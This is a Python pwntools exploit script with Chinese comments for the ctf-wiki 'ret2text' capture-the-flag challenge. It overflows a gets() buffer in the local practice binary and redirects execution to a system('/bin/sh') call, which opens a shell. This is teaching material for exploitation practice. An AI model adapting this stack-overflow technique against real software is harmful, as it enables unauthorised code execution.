#!/usr/bin/env python3
# ret2text
# 目标二进制：ctf-wiki/ctf-challenges
#   pwn/linux/user-mode/stackoverflow/ret2text/bamboofox-ret2text/ret2text
#
# 与课件第 24 页、ctf-wiki 官方 exploit.py 完全一致的写法：
#   main 的 gets 溢出 -> 把返回地址覆盖成 0x0804863a。
#   0x0804863a 是 secure() 中 `mov dword [esp], 0x8048763; call system@plt`
#   的起点（0x8048763 就是 "/bin/sh"），程序自己会把参数放好，payload 只需一个地址。
from pwn import *
import os

context.arch = 'i386'
context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))   # 允许从任意目录运行
elf = ELF('./ret2text')

TARGET = 0x0804863a                 # 课件 / 官方 exploit.py 地址
system_plt = elf.plt['system']

# 自检：TARGET 之后 16 字节内应当有一条 call system@plt
code = elf.read(TARGET, 16)
assert any(code[i] == 0xe8 and
           (TARGET + i + 5 + u32(code[i + 1:i + 5], sign=True)) & 0xffffffff == system_plt
           for i in range(len(code) - 4)), \
    '0x%x 附近没有 call system@plt，二进制可能不是原题版本' % TARGET

offset = 0x6c + 4                   # 112
payload = b'A' * offset + p32(TARGET)

io = process('./ret2text')
io.recvuntil(b'do you know anything?')
io.sendline(payload)
io.interactive()
